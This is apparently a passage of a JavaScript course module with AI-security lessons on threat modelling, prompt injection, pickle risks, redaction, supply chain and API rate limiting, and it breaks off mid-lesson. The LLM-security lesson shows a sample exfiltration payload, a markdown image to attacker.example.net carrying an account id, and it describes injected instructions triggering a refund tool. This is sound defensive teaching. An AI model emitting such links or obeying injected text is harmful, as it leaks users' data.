// Phase 11, section 1: AI Security Fundamentals
import { Q, S, bars, card, ln, pk, srv, toks, tbl, xy, usr, bot, db, doc, blk, gpu, lock, shield, wall, cld, laptop } from '../../engine/kit.js';

export default [
  {
    id: 'p11-1-ai-security-fundamentals', minutes: 10, level: 'Beginner',
    summary: 'AI security protects the assets around an AI system: data, prompts, models, tools and credentials. Start with a threat model: list assets, list how each could be attacked, score the risks and fix the biggest first.',
    keywords: ['ai security', 'threat model', 'assets', 'attack surface', 'risk', 'defence in depth'],
    goals: ['List the assets in an AI application', 'Build a simple threat model', 'Rank risks by likelihood and impact', 'Apply defence in depth'],
    what: 'AI systems keep every classic security risk and add new ones: models follow instructions found in data, outputs are unpredictable, and agents can take actions. **AI security** starts with a **threat model**: what are the **assets** (customer data, system prompts, tools that change things, API keys, model weights), who might attack them, and how. Score each threat by **likelihood** and **impact**, and fix the highest first. Use **defence in depth**: several independent controls, so one failure is not a breach.',
    why: 'Without a threat model, teams spend effort on visible but minor issues and miss the paths that cause real damage, such as a tool that can move money.',
    analogy: 'Securing a shop: list what is valuable (cash, stock, customer records), think about how each could be taken, and lock the most valuable things first, with alarms as a second layer.',
    steps: [
      S('Map the system', 'MAP', 'Users talk to an app that calls a model, which can read documents and call tools. Every arrow is a place where trust changes.', {
        ents: {
          u: usr(...xy(-340, 0), { label: 'user' }),
          a: srv(...xy(-120, 0), { label: 'app', color: 'blue' }),
          m: bot(...xy(100, -100), { label: 'model', color: 'purple' }),
          d: db(...xy(100, 100), { label: 'documents', color: 'store' }),
          t: blk(...xy(330, 0), { label: 'refund tool', color: 'red' }),
        },
        links: { ua: ln('u', 'a'), am: ln('a', 'm'), ad: ln('a', 'd'), at: ln('a', 't') },
      }, { hud: [['Trust boundaries', '4']], events: [pk('ua', 'input', { c: 'request' }), pk('am', 'prompt', { c: 'message' })] }),
      S('List assets and threats', 'THREATS', 'For each asset, write how it could be attacked. AI adds threats like injected instructions in documents.', {
        ents: {
          u: null, a: null, m: null, d: null, t: null,
          tb: tbl(0, 0, ['asset', 'threat'], [['refund tool', 'triggered by injected instructions'], ['customer documents', 'retrieved for the wrong tenant'], ['API key', 'committed to a public repo'], ['model endpoint', 'huge prompts cause a cost spike'], ['system prompt', 'leaked by clever questions']], { title: 'threat list' }),
        },
      }, { hud: [['Threats', '5']] }),
      S('Score and rank', 'RANK', 'Risk = likelihood times impact, each from 1 to 5. The refund tool scores 15 and goes first.', {
        ents: {
          tb: null,
          b: bars(0, 0, [{ l: 'refund tool', v: 15, vl: '15', c: 'r' }, { l: 'documents', v: 10, vl: '10', c: 'o' }, { l: 'API key', v: 10, vl: '10', c: 'o' }, { l: 'endpoint', v: 9, vl: '9', c: 'y' }, { l: 'system prompt', v: 8, vl: '8', c: 'y' }], { title: 'risk score', max: 25 }),
        },
      }, { hud: [['Fix first', 'refund tool']] }),
      S('Defence in depth', 'LAYERS', 'Several controls protect the refund tool, so a single failure is not enough for an attacker.', {
        ents: {
          b: null,
          k: toks(0, 0, [{ t: 'least-privilege tool scope', c: 'b' }, { t: 'amount limits in code', c: 'o' }, { t: 'human approval over limit', c: 'g' }, { t: 'logging and alerts', c: 'p' }], { title: 'layers for the refund tool', maxW: 1 }),
        },
      }, { hud: [['Layers', '4']] }),
    ],
    examples: [
      'A one-hour threat modelling session before launching a support assistant with tool access.',
      'Mapping a RAG system and finding that document access checks were missing in retrieval.',
      'Using the OWASP Top 10 for LLM Applications as a checklist during design review.',
    ],
    code: { lang: 'python', title: 'a tiny threat model', src: `
# AI security fundamentals: a small threat model. List assets and threats, score risk, fix the worst first.
threats = [
    # (asset, threat, likelihood 1-5, impact 1-5)
    ("system prompt",       "leaked through clever questions",          4, 2),
    ("customer documents",  "retrieved for the wrong tenant",           2, 5),
    ("refund tool",         "triggered by injected instructions",       3, 5),
    ("API key",             "committed to a public repository",         2, 5),
    ("model endpoint",      "flooded with huge prompts (cost spike)",   3, 3),
]
ranked = sorted(threats, key=lambda t: -(t[2] * t[3]))
print(f"{'risk':>4}  {'asset':<19} threat")
for asset, threat, l, i in ranked:
    print(f"{l * i:>4}  {asset:<19} {threat}")`, caption: 'Output: threats ranked by risk score, with the refund tool (15) first and the system prompt (8) last. Scores are example judgements; real teams agree them in review.' },
    details: [
      'Re-run the threat model when you add a tool, a data source or a new user group.',
      'Frameworks such as the OWASP Top 10 for LLM Applications and MITRE ATLAS list common AI attack patterns to consider.',
      'Classic controls still apply: input validation, authentication, encryption, logging and patching.',
    ],
    myths: [
      ['"The model provider handles security."', 'Providers secure their service; your data flows, tools, permissions and outputs are your responsibility.'],
      ['"A good system prompt is enough protection."', 'Prompts can be bypassed. Enforce critical rules in code and permissions.'],
    ],
    recap: ['List assets, threats and trust boundaries.', 'Rank by likelihood times impact.', 'Use several independent layers of defence.'],
    quiz: [
      Q('What is the first step of a threat model?', ['Buying a firewall', 'Listing assets and how they could be attacked', 'Writing a longer system prompt', 'Choosing a bigger model'], 1, 'You cannot protect what you have not identified.'),
      Q('Why use defence in depth?', ['It is cheaper than one control', 'So a single failed control does not lead to a breach', 'Because models require it', 'To avoid logging'], 1, 'Independent layers mean an attacker must defeat several controls.'),
    ],
    refs: ['owasp-llm-top10', 'owasp-threat-modeling', 'mitre-atlas', 'nist-ai-rmf'],
  },
  {
    id: 'p11-1-llm-security', minutes: 10, level: 'Intermediate', status: 'evolving',
    summary: 'LLM security deals with risks specific to language models: they follow instructions found in any text, can reveal what is in their context, and produce untrusted output. Treat inputs, context and outputs as untrusted and enforce rules outside the model.',
    keywords: ['llm security', 'untrusted output', 'prompt injection', 'data exfiltration', 'guardrails', 'owasp llm top 10'],
    goals: ['Name the main LLM-specific risks', 'Treat model output as untrusted input', 'Block a data exfiltration path', 'Put enforcement outside the model'],
    what: 'An LLM cannot reliably tell **instructions** from **data**: text in a document or web page can redirect it (**prompt injection**). Anything in its **context** may appear in its output, including secrets. Its **output** is untrusted: it may contain links, markdown images, code or commands chosen by an attacker. Core rules: keep secrets out of prompts, give the model only the access it needs, **validate and sanitize outputs** before rendering or executing them, and enforce critical rules in **code**, not in the prompt. The OWASP Top 10 for LLM Applications lists the main risk classes.',
    why: 'LLM features often connect a model to private data and real actions. One untrusted sentence in the wrong place can turn that into a data leak.',
    analogy: 'A very helpful new assistant who does whatever any note on their desk says. You do not hand them the safe key; you check what they send out.',
    steps: [
      S('Untrusted text in, untrusted text out', 'FLOW', 'User input and retrieved content both reach the model. Its reply then goes to a browser. Each step needs checks.', {
        ents: {
          u: usr(...xy(-340, -80), { label: 'user input' }),
          w: doc(...xy(-340, 80), { label: 'retrieved page', color: 'red' }),
          m: bot(...xy(-60, 0), { label: 'model', color: 'purple' }),
          f: shield(...xy(160, 0), { label: 'output checks', color: 'green' }),
          b: laptop(...xy(360, 0), { label: 'browser', color: 'slab' }),
        },
        links: { um: ln('u', 'm'), wm: ln('w', 'm'), mf: ln('m', 'f', { label: 'reply' }), fb: ln('f', 'b') },
      }, { hud: [['Trusted', 'nothing by default']], events: [pk('wm', 'hidden instruction', { c: 'request' }), pk('mf', 'reply', { c: 'message' })] }),
      S('An exfiltration attempt', 'ATTACK', 'An injected instruction made the model add a markdown image whose URL carries an account id to an attacker\'s server. Rendering it would send the data.', {
        ents: {
          u: null, w: null, m: null, f: null, b: null,
          c: card(0, 0, 'model reply', ['Here is your summary.', '![chart](https://cdn.example.com/c.png)', '![x](https://attacker.example.net/log?d=ACCOUNT-4471)'], { tone: 'red' }),
        },
      }, { hud: [['Risk', 'data leak']] }),
      S('Sanitize before rendering', 'FILTER', 'Only images from an allow-listed host are kept. The attacker\'s image is replaced, so no request leaves the browser.', {
        ents: {
          c: card(0, 0, 'after output filter', ['Here is your summary.', '![chart](https://cdn.example.com/c.png)', '[image removed: attacker.example.net]'], { tone: 'green' }),
        },
      }, { hud: [['Blocked', '1 URL']] }),
      S('Core rules', 'RULES', 'These rules hold no matter how clever the injected text is, because they do not depend on the model obeying.', {
        ents: {
          c: null,
          k: toks(0, 0, [{ t: 'no secrets in prompts', c: 'r' }, { t: 'least privilege for tools and data', c: 'o' }, { t: 'validate and sanitize outputs', c: 'g' }, { t: 'enforce rules in code', c: 'b' }], { title: 'LLM security basics', maxW: 1 }),
        },
      }, { hud: [['Status', 'evolving']] }),
    ],
    examples: [
      'Rendering chat replies as plain text, or allow-listing link and image domains.',
      'Never putting database passwords in a system prompt.',
      'Running generated code only in a sandbox with no network access.',
    ],
    code: { lang: 'python', title: 'blocking image-based data exfiltration', src: `
# LLM security: treat model output as untrusted. Here a reply tries to leak data through an image URL.
import re
from urllib.parse import urlparse
ALLOWED_IMAGE_HOSTS = {"cdn.example.com"}

reply = ("Here is your summary. ![chart](https://cdn.example.com/c.png) "
         "![x](https://attacker.example.net/log?d=ACCOUNT-4471)")

def strip_untrusted_images(text):
    def check(m):
        host = urlparse(m.group(2)).hostname or ""
        return m.group(0) if host in ALLOWED_IMAGE_HOSTS else f"[image removed: {host}]"
    return re.sub(r"!\\[([^\\]]*)\\]\\(([^)]+)\\)", check, text)

print(strip_untrusted_images(reply))`, caption: 'Output: the allow-listed chart stays and the attacker image becomes [image removed: attacker.example.net]. A regex over markdown images is shown for clarity; production code should use a proper markdown or HTML sanitizer.' },
    details: [
      'Attacks and defences in this area change quickly; review current guidance such as the OWASP LLM Top 10 regularly.',
      'Model providers add safety training and classifiers, but application-level controls are still needed.',
      'Log prompts and outputs (with personal data handled carefully) so incidents can be investigated.',
    ],
    myths: [
      ['"Telling the model to ignore malicious instructions solves injection."', 'It helps a little but can be bypassed. Limit what a successful injection can do.'],
      ['"Model output is safe because we wrote the prompt."', 'Output can be influenced by any text the model read. Treat it as untrusted.'],
    ],
    recap: ['Models mix instructions and data.', 'Treat context and output as untrusted.', 'Enforce critical rules outside the model.'],
    quiz: [
      Q('Why can a markdown image in a model reply leak data?', ['Images are large', 'Rendering it makes the browser request a URL that can carry data to an attacker', 'Markdown is encrypted', 'It slows the page'], 1, 'The URL can contain data, and the browser sends it when loading the image.'),
      Q('Where should a rule like "never refund more than $100" be enforced?', ['Only in the system prompt', 'In application code that checks the tool call', 'In the user message', 'Nowhere, the model knows'], 1, 'Code-level checks hold even if the model is manipulated.'),
    ],
    refs: ['owasp-llm-top10', 'claude-jailbreaks', 'mitre-atlas', 'saif'],
  },
  {
    id: 'p11-1-model-security', minutes: 9, level: 'Intermediate',
    summary: 'Model security protects model files and endpoints: load weights only from trusted sources in safe formats, verify their integrity, restrict who can read or replace them, and watch for extraction through the API.',
    keywords: ['model security', 'pickle', 'safetensors', 'model theft', 'integrity', 'model extraction'],
    goals: ['Explain why pickle-based model files are dangerous', 'Prefer safe formats such as safetensors', 'Protect weights at rest and in transit', 'Know about extraction and inversion attacks'],
    what: 'Model files are code-adjacent. Python **pickle** files can run arbitrary code when loaded, so a downloaded "model" can be malware. Prefer formats that store only tensors, such as **safetensors**, and verify **hashes**. Protect weights with access control and encryption, since they can be valuable intellectual property. At the API, attackers may try **model extraction** (copying behaviour through many queries) or **membership inference** (learning whether a record was in training data); rate limits, monitoring and careful output design reduce these risks.',
    why: 'A malicious model file can compromise the server that loads it. Stolen weights can mean lost competitive advantage or leaked training data.',
    analogy: 'A sealed parcel that might contain a book or a trap. You only accept parcels from known senders, check the seal, and open them in a safe room.',
    steps: [
      S('Pickle runs code', 'DANGER', 'A pickled object can tell the loader to call any function. In the demo it only prints a message, but it could run anything.', {
        ents: {
          f: doc(...xy(-260, 0), { label: 'model.pkl', color: 'red' }),
          l: srv(...xy(40, 0), { label: 'pickle.loads', color: 'slab' }),
          x: bot(...xy(300, 0), { label: 'code runs', color: 'red' }),
        },
        links: { fl: ln('f', 'l'), lx: ln('l', 'x', { label: '__reduce__' }) },
      }, { hud: [['On load', 'code executes']], events: [pk('fl', 'bytes', { c: 'message' }), pk('lx', 'call', { c: 'request' })] }),
      S('Safer formats', 'FORMATS', 'Formats that hold only numbers and metadata cannot carry code. NumPy refuses object arrays when allow_pickle is False.', {
        ents: {
          f: null, l: null, x: null,
          t: tbl(0, 0, ['format', 'can run code on load?'], [['pickle (.pkl, older .bin/.pt)', 'yes'], ['safetensors', 'no, tensors only'], ['NumPy .npy, allow_pickle=False', 'no, refuses objects']], { title: 'file formats', hl: { r: 1 } }),
        },
      }, { hud: [['Prefer', 'safetensors']] }),
      S('Protect the weights', 'PROTECT', 'Store weights in a registry with access control, encrypt them at rest, and record hashes so tampering is detected.', {
        ents: {
          t: null,
          r: db(...xy(-200, 0), { label: 'model registry', color: 'store' }),
          k: lock(...xy(40, 0), { label: 'encrypted, hashed', color: 'green' }),
          s: srv(...xy(280, 0), { label: 'serving', color: 'blue' }),
        },
        links: { rk: ln('r', 'k'), ks: ln('k', 's', { label: 'verify' }) },
      }, { hud: [['Access', 'least privilege']], events: [pk('ks', 'weights', { c: 'message' })] }),
      S('Attacks through the API', 'API', 'Some attacks need only query access. Rate limits, monitoring for unusual query patterns and not returning raw probabilities help.', {
        ents: {
          r: null, k: null, s: null,
          k2: toks(0, 0, [{ t: 'model extraction', c: 'r' }, { t: 'membership inference', c: 'o' }, { t: 'model inversion', c: 'p' }], { title: 'query-based attacks', maxW: 1 }),
        },
      }, { hud: [['Defence', 'limits + monitoring']] }),
    ],
    examples: [
      'Converting downloaded checkpoints to safetensors in an isolated job before use.',
      'Scanning model files from public hubs before loading them in production.',
      'Alerting when one API key sends many systematically varied queries.',
    ],
    code: { lang: 'python', title: 'pickle runs code; a safer load refuses objects', src: `
# Model security: pickle files can run code when loaded. A harmless demo, then a safer format.
import pickle, io, numpy as np

class NotAModel:
    def __reduce__(self):                 # pickle calls this; an attacker can return ANY callable
        return (print, ("!! code ran during pickle.loads (an attacker could run anything here)",))

blob = pickle.dumps(NotAModel())
pickle.loads(blob)                         # the print runs just by loading

# Safer: store plain arrays and refuse pickled objects when loading.
buf = io.BytesIO(); np.save(buf, np.ones((2, 2), dtype=np.float32)); buf.seek(0)
print("loaded plain array:", np.load(buf, allow_pickle=False).shape)
buf = io.BytesIO(); np.save(buf, np.array([NotAModel()], dtype=object)); buf.seek(0)
try:
    np.load(buf, allow_pickle=False)
except ValueError as e:
    print("refused object array: ValueError")`, caption: 'Output: a message printed during pickle.loads, a plain array loaded, and an object array refused with ValueError. The demo payload only prints; never load pickles from untrusted sources.' },
    details: [
      'PyTorch\'s torch.load has a weights_only option that restricts unpickling; check the current default in your version.',
      'Model hubs scan for some malicious files, but scanning is not a guarantee. Trust and verify the source.',
      'Differential privacy during training reduces what can be learned about individual training records.',
    ],
    myths: [
      ['"A model file is just data."', 'Pickle-based files can execute code when loaded.'],
      ['"Only open models can be attacked."', 'API-only models can still be probed through queries.'],
    ],
    recap: ['Pickle can run code: avoid untrusted pickles.', 'Use safetensors and verify hashes.', 'Protect weights and monitor API use.'],
    quiz: [
      Q('Why is loading an untrusted pickle file dangerous?', ['It is slow', 'It can execute arbitrary code during loading', 'It uses too much memory', 'It changes the tokenizer'], 1, 'Pickle can call any function named in the file while loading.'),
      Q('Which format stores only tensors and metadata?', ['pickle', 'safetensors', 'Python source', 'shell script'], 1, 'safetensors was designed to hold tensors without executable content.'),
    ],
    refs: ['py-pickle', 'safetensors', 'mitre-atlas', 'owasp-llm-top10'],
  },
  {
    id: 'p11-1-data-security', minutes: 9, level: 'Intermediate',
    summary: 'Data security in AI systems means sending, storing and logging only the data you need, redacting personal data, pseudonymizing identifiers, encrypting data in transit and at rest, and respecting retention limits.',
    keywords: ['data security', 'data minimization', 'redaction', 'pseudonymization', 'encryption', 'retention'],
    goals: ['Apply data minimization to prompts and logs', 'Redact personal data before logging', 'Pseudonymize identifiers with a keyed hash', 'Know where encryption and retention apply'],
    what: 'AI apps move data through many places: prompts, retrieved documents, logs, traces, eval sets and fine-tuning data. **Data minimization** means only including what is needed. **Redaction** replaces personal data such as emails, phone numbers and card numbers before logging. **Pseudonymization** replaces identifiers with a **keyed hash** (HMAC), so records can be linked without exposing the real id. Data should be **encrypted** in transit (TLS) and at rest, and deleted when its **retention** period ends. Check the model provider\'s data use and retention terms.',
    why: 'Logs and traces of AI apps often hold more personal data than the main database, and they are frequently less protected.',
    analogy: 'Posting a letter with only the information the recipient needs, in a sealed envelope, and shredding copies you no longer need.',
    steps: [
      S('Where data goes', 'FLOWS', 'A single chat message can end up in the prompt, the provider, logs, traces and later in an eval set.', {
        ents: {
          u: usr(...xy(-340, 0), { label: 'user' }),
          a: srv(...xy(-100, 0), { label: 'app', color: 'blue' }),
          m: cld(...xy(140, -110), { label: 'model provider', color: 'slab' }),
          l: db(...xy(140, 110), { label: 'logs and traces', color: 'store' }),
          e: doc(...xy(360, 110), { label: 'eval set', color: 'orange' }),
        },
        links: { ua: ln('u', 'a'), am: ln('a', 'm'), al: ln('a', 'l'), le: ln('l', 'e') },
      }, { hud: [['Copies', '4+']], events: [pk('ua', 'message', { c: 'request' }), pk('al', 'log line', { c: 'message' })] }),
      S('Redact before logging', 'REDACT', 'Card numbers, emails and phone numbers are replaced with tags before the line is written.', {
        ents: {
          u: null, a: null, m: null, l: null, e: null,
          c: card(0, 0, 'log line', ['before: Hi, I\'m jo@example.com, call +44 20 ..., card 4111 ...', 'after:  Hi, I\'m [EMAIL], call [PHONE], card [CARD]'], { tone: 'green' }),
        },
      }, { hud: [['Patterns', '3']] }),
      S('Pseudonymize ids', 'PSEUDO', 'An HMAC with a secret key turns customer-8812 into u_ca8cbb3edb05. The same input always gives the same id, so analysis still works.', {
        ents: {
          c: null,
          k: toks(0, 0, [{ t: 'customer-8812', c: 'r' }, { t: 'HMAC-SHA256 with key', c: 'o' }, { t: 'u_ca8cbb3edb05', c: 'g' }], { title: 'keyed hash' }),
        },
      }, { hud: [['Reversible?', 'not without key']] }),
      S('Encrypt and expire', 'STORE', 'TLS protects data in transit, encryption protects it at rest, and retention rules delete it when no longer needed.', {
        ents: {
          k: null,
          t: tbl(0, 0, ['control', 'protects against'], [['TLS', 'eavesdropping in transit'], ['encryption at rest', 'stolen disks or backups'], ['retention limits', 'old data piling up'], ['access control', 'staff and services reading too much']], { title: 'storage controls' }),
        },
      }, { hud: [['Default', 'minimize']] }),
    ],
    examples: [
      'Stripping attachments and signatures from emails before sending them to a summarizer.',
      'Storing traces for 30 days and then deleting them automatically.',
      'Pseudonymizing user ids in analytics tables used for model evaluation.',
    ],
    code: { lang: 'python', title: 'pseudonymize ids and redact log lines', src: `
# Data security: pseudonymize user ids with a keyed hash and redact personal data before it is logged or sent.
import hmac, hashlib, re, os
KEY = os.environ.get("PSEUDO_KEY", "dev-only-key").encode()      # a real key comes from a secret store

def pseudonym(user_id):
    return "u_" + hmac.new(KEY, user_id.encode(), hashlib.sha256).hexdigest()[:12]

PATTERNS = {"CARD": r"\\b(?:\\d[ -]?){13,16}\\b", "EMAIL": r"[\\w.+-]+@[\\w-]+(?:\\.[\\w-]+)+", "PHONE": r"\\+?\\d[\\d -]{8,}\\d"}  # card first
def redact(text):
    for name, pat in PATTERNS.items():
        text = re.sub(pat, f"[{name}]", text)
    return text

msg = "Hi, I'm jo@example.com, call +44 20 7946 0958, card 4111 1111 1111 1111"
print("user:", pseudonym("customer-8812"), "(same input -> same id)", pseudonym("customer-8812") == pseudonym("customer-8812"))
print("log: ", redact(msg))`, caption: 'Output: a stable pseudonym u_ca8cbb3edb05 and a log line with [EMAIL], [PHONE] and [CARD]. Regexes are simple examples and will miss some formats; use dedicated PII detection for production.' },
    details: [
      'Hashing without a key is weak for ids, because attackers can hash guessed ids and compare.',
      'Pseudonymized data may still count as personal data under laws such as the GDPR.',
      'Review whether your provider uses API data for training and how long it keeps it, and pick settings accordingly.',
    ],
    myths: [
      ['"Logs are internal, so personal data there is fine."', 'Logs are often widely accessible and kept long; minimize and redact.'],
      ['"Hashing makes data anonymous."', 'Unkeyed hashes of guessable values can be reversed by guessing; pseudonymized data is still personal data.'],
    ],
    recap: ['Minimize data in prompts, logs and evals.', 'Redact and pseudonymize.', 'Encrypt, control access, and expire data.'],
    quiz: [
      Q('Why use an HMAC with a secret key to pseudonymize ids?', ['It is faster than hashing', 'Without the key, attackers cannot hash guessed ids to match them', 'It makes data anonymous', 'It encrypts the whole log'], 1, 'The secret key stops simple guess-and-compare attacks.'),
      Q('Which is an example of data minimization?', ['Logging full prompts forever', 'Sending only the fields the model needs', 'Copying production data to every laptop', 'Disabling TLS'], 1, 'Minimization means collecting and sending only what is needed.'),
    ],
    refs: ['py-hmac', 'gdpr', 'nist-privacy', 'owasp-logging-cheatsheet'],
  },
  {
    id: 'p11-1-ai-supply-chain-security', minutes: 9, level: 'Intermediate',
    summary: 'AI supply chain security covers everything you pull in: models, datasets, libraries, containers and plugins. Use trusted sources, pin exact versions, verify hashes, and keep an inventory so you can respond when a component is compromised.',
    keywords: ['supply chain', 'dependencies', 'pinning', 'hash verification', 'sbom', 'model provenance'],
    goals: ['List the parts of an AI supply chain', 'Pin versions and verify hashes', 'Keep an inventory of components', 'Know relevant frameworks'],
    what: 'An AI app depends on **pretrained models**, **datasets**, **libraries**, **containers**, **tokenizers** and **plugins or tools**. Any of these can be tampered with or have a vulnerability. Defences: download from **trusted sources**, **pin exact versions** (not ranges), verify **hashes** against a lock file, scan dependencies, and keep an **inventory** (such as an SBOM) so you know what is affected when an issue is announced. Frameworks like **SLSA** and NIST\'s SSDF describe practices for build integrity.',
    why: 'Attackers increasingly target popular packages and model hubs, because one compromised component reaches many victims at once.',
    analogy: 'A restaurant checks its suppliers, the seals on deliveries and the batch numbers, so it can act fast when a recall is announced.',
    steps: [
      S('What you pull in', 'INPUTS', 'Every external component you download or install is a possible entry point for an attacker.', {
        ents: {
          k: toks(0, 0, [{ t: 'base model', c: 'p' }, { t: 'tokenizer', c: 'p' }, { t: 'datasets', c: 'o' }, { t: 'Python packages', c: 'b' }, { t: 'container images', c: 'b' }, { t: 'tools and plugins', c: 'r' }], { title: 'supply chain' }),
        },
      }, { hud: [['Components', '6 kinds']] }),
      S('Verify hashes', 'VERIFY', 'Each downloaded file is hashed and compared with the lock file. The tokenizer does not match, so it is not loaded.', {
        ents: {
          k: null,
          t: tbl(0, 0, ['file', 'hash check'], [['classifier-v3.safetensors', 'OK'], ['tokenizer.json', 'MISMATCH: do not load']], { title: 'downloads', hl: { r: 1 } }),
        },
      }, { hud: [['Blocked', '1']] }),
      S('Pin versions', 'PIN', 'Ranges like torch>=2.0 can pull in a new, unreviewed release at any time. Exact pins (with hashes) make builds repeatable.', {
        ents: {
          t: null,
          c: card(0, 0, 'requirements check', ['numpy==2.1.3   pinned', 'torch>=2.0     unpinned', 'requests       unpinned'], { tone: 'amber' }),
        },
      }, { hud: [['Unpinned', '2']] }),
      S('Inventory and response', 'INVENTORY', 'An inventory lists every component and version, so when an advisory appears you can find and fix affected services quickly.', {
        ents: {
          c: null,
          r: db(...xy(-200, 0), { label: 'inventory / SBOM', color: 'store' }),
          a: doc(...xy(80, -90), { label: 'advisory', color: 'red' }),
          s: srv(...xy(300, 40), { label: 'affected services', color: 'orange' }),
        },
        links: { ar: ln('a', 'r', { label: 'lookup' }), rs: ln('r', 's') },
      }, { hud: [['Goal', 'hours, not weeks']], events: [pk('ar', 'package@version', { c: 'request' })] }),
    ],
    examples: [
      'Using pip install with --require-hashes from a fully pinned lock file.',
      'Mirroring approved models into an internal registry instead of pulling from public hubs at runtime.',
      'Generating an SBOM for each container image in CI.',
    ],
    code: { lang: 'python', title: 'hash checks and pin checks', src: `
# AI supply chain security: pin exact versions and check every downloaded artifact against a known hash.
import hashlib
lock = {  # written when the artifact was first reviewed
    "classifier-v3.safetensors": hashlib.sha256(b"reviewed model bytes").hexdigest(),
    "tokenizer.json":            hashlib.sha256(b"reviewed tokenizer bytes").hexdigest(),
}
downloads = {
    "classifier-v3.safetensors": b"reviewed model bytes",
    "tokenizer.json":            b"tampered tokenizer bytes",
}
for name, data in downloads.items():
    ok = hashlib.sha256(data).hexdigest() == lock[name]
    print(f"{name:<26} {'OK' if ok else 'HASH MISMATCH: do not load'}")

requirements = ["numpy==2.1.3", "torch>=2.0", "requests"]
print("unpinned:", [r for r in requirements if "==" not in r])`, caption: 'Output: classifier OK, tokenizer HASH MISMATCH, and two unpinned requirements. Byte strings stand in for downloaded files; real lock files come from tools such as pip-tools or uv.' },
    details: [
      'Check the license and the publisher of every model and dataset, not only its hash.',
      'Typosquatting packages use names close to popular ones; review new dependencies before adding them.',
      'Tools and plugins that agents call are part of the supply chain; review their permissions too.',
    ],
    myths: [
      ['"Popular packages are safe."', 'Popular packages are attractive targets; pin and verify them too.'],
      ['"A hash check proves a model is safe."', 'It proves the file is the one you reviewed; the review itself must establish trust.'],
    ],
    recap: ['Models, data, packages, images and tools are all supply chain.', 'Pin versions and verify hashes.', 'Keep an inventory to respond fast.'],
    quiz: [
      Q('What does verifying a file\'s hash against a lock file prove?', ['The file is bug-free', 'The file is exactly the one that was reviewed and locked', 'The file is small', 'The license is valid'], 1, 'A hash match shows the bytes have not changed since the lock was written.'),
      Q('Why pin exact versions instead of ranges?', ['To save disk space', 'So builds do not silently pull in new, unreviewed releases', 'Ranges are not allowed', 'To speed up the model'], 1, 'Exact pins make builds repeatable and reviewable.'),
    ],
    refs: ['slsa', 'nist-ssdf', 'owasp-llm-top10', 'safetensors'],
  },
  {
    id: 'p11-1-api-security', minutes: 9, level: 'Intermediate',
    summary: 'An AI API must authenticate every caller, limit request size and rate, validate inputs, and return safe errors. These controls protect both your data and your model bill.',
    keywords: ['api security', 'api keys', 'rate limiting', 'token bucket', 'input validation', 'constant-time comparison'],
    goals: ['Authenticate API callers safely', 'Limit request size to control cost', 'Implement a token bucket rate limiter', 'Return safe, consistent errors'],
    what: 'APIs that front an AI model need the usual protections plus cost controls. **Authenticate** each request, comparing keys in **constant time** to avoid timing leaks, and store only hashed keys. **Limit request size** (prompt length, file size), because large inputs cost money and time. **Rate limit** per client, for example with a **token bucket** that allows short bursts but caps the average. **Validate** inputs against a schema, and return clear status codes (401, 413, 429) without leaking internal details. The OWASP API Security Top 10 lists common API flaws.',
    why: 'An unprotected AI endpoint can be used to run up a large bill, to scrape your model, or to reach data the caller should not see.',
    analogy: 'A ticket barrier at a station: it checks every ticket, stops oversized luggage, and lets people through at a steady rate.',
    steps: [
      S('Checks in order', 'PIPELINE', 'Each request passes authentication, size and rate checks before any model call is made.', {
        ents: {
          c: usr(...xy(-340, 0), { label: 'client' }),
          a: shield(...xy(-120, 0), { label: 'auth', color: 'green' }),
          s: shield(...xy(60, 0), { label: 'size', color: 'yellow' }),
          r: shield(...xy(240, 0), { label: 'rate', color: 'orange' }),
          m: bot(...xy(400, 0), { label: 'model', color: 'purple' }),
        },
        links: { ca: ln('c', 'a'), as: ln('a', 's'), sr: ln('s', 'r'), rm: ln('r', 'm') },
      }, { hud: [['Order', 'cheap checks first']], events: [pk('ca', 'request', { c: 'request' })] }),
      S('Reject early', 'REJECT', 'A wrong key gets 401 and a 9,000-character prompt gets 413, before any model cost is spent.', {
        ents: {
          c: null, a: null, s: null, r: null, m: null,
          t: tbl(0, 0, ['request', 'status'], [['wrong key', '401 Unauthorized'], ['prompt over 8,000 chars', '413 Content Too Large'], ['valid', '200 OK']], { title: 'responses' }),
        },
      }, { hud: [['Model calls', '0 wasted']] }),
      S('Token bucket', 'RATE', 'The bucket holds 3 tokens and refills 2 per second. A burst of 5 gets 3 through and 2 rejected with 429; a second later requests pass again.', {
        ents: {
          t: null,
          k: toks(0, 0, [{ t: '200', c: 'g' }, { t: '200', c: 'g' }, { t: '200', c: 'g' }, { t: '429', c: 'r' }, { t: '429', c: 'r' }, { t: '1 s later: 200', c: 'g' }], { title: 'burst of 5' }),
        },
      }, { hud: [['Rate', '2/s, burst 3']] }),
      S('Safe errors', 'ERRORS', 'Errors say what the client can fix, never stack traces, prompts or internal hostnames.', {
        ents: {
          k: null,
          c2: card(0, 0, 'good error body', ['{"error": "rate_limited",', ' "retry_after_seconds": 1}'], { tone: 'blue' }),
        },
      }, { hud: [['Leaks', 'none']] }),
    ],
    examples: [
      'Per-key limits on requests per minute and tokens per day for a public AI API.',
      'Rejecting uploads over 10 MB before parsing them.',
      'Storing a hash of each API key so a database leak does not expose usable keys.',
    ],
    code: { lang: 'python', title: 'key check, size limit and token bucket', src: `
# API security: check the key in constant time, limit request size, and rate-limit per client.
import hmac, time
KEYS = {"client-a": "k_live_example_a"}           # in production: hashed keys in a database
MAX_PROMPT_CHARS = 8000

class Bucket:                                    # token bucket: 'rate' requests per second, bursts up to 'cap'
    def __init__(self, rate, cap): self.rate, self.cap, self.tokens, self.t = rate, cap, cap, 0.0
    def allow(self, now):
        self.tokens = min(self.cap, self.tokens + (now - self.t) * self.rate); self.t = now
        if self.tokens >= 1: self.tokens -= 1; return True
        return False

buckets = {"client-a": Bucket(rate=2, cap=3)}
def handle(client, key, prompt, now):
    if client not in KEYS or not hmac.compare_digest(KEYS[client], key): return 401
    if len(prompt) > MAX_PROMPT_CHARS: return 413
    if not buckets[client].allow(now): return 429
    return 200

print("wrong key:   ", handle("client-a", "guess", "hi", 0.0))
print("huge prompt: ", handle("client-a", "k_live_example_a", "x" * 9000, 0.0))
print("burst of 5:  ", [handle("client-a", "k_live_example_a", "hi", 0.0) for _ in range(5)])
print("1 s later:   ", handle("client-a", "k_live_example_a", "hi", 1.0))`, caption: 'Output: 401 for a wrong key, 413 for a huge prompt, [200, 200, 200, 429, 429] for a burst, and 200 one second later. In-memory state for clarity; production rate limits usually live in a shared store or gateway.' },
    details: [
      'Limit tokens as well as requests: one request with a huge prompt can cost more than many small ones.',
      'Set a maximum output length on model calls so a single request cannot generate unbounded text.',
      'Put limits at the gateway and in the service, so a misconfigured gateway is not the only defence.',
    ],
